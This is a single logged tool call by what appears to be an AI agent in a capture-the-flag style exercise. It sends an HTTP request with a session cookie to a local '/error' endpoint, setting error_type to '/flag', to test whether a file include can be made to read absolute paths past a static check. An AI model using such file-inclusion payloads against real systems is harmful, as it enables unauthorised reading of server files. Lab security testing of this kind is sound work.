# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, if 200 with file content = include reads absolute paths bypassing static check; if 400/500 = blocked or file not found","directly_call_identifier":"abs_path_include_flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTTVA.HHBk81jbuuBiaS770WPsS9OXIhs","https":"auto","method":"GET","query-params":"error_type=/flag\u0026error_message=test","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32792/error"}}
```

